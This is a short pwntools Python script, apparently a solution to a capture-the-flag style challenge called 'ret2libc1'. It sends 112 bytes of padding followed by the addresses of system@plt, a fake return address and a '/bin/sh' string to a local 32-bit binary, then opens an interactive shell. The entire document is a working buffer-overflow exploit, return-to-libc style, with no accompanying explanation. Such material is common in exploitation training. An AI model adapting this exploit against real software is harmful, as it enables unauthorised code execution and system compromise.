from pwn import *

context(arch='i386', os='linux', log_level='debug')

p = process('./ret2libc1')

offset     = 112
system_plt = 0x08048460   # system@plt
binsh      = 0x08048720   # "/bin/sh" pwntools ELF.search实测值
fake_ret   = 0xdeadbeef

payload = flat(
    b'A' * offset,
    system_plt,
    fake_ret,
    binsh
)

p.sendline(payload)
p.interactive()
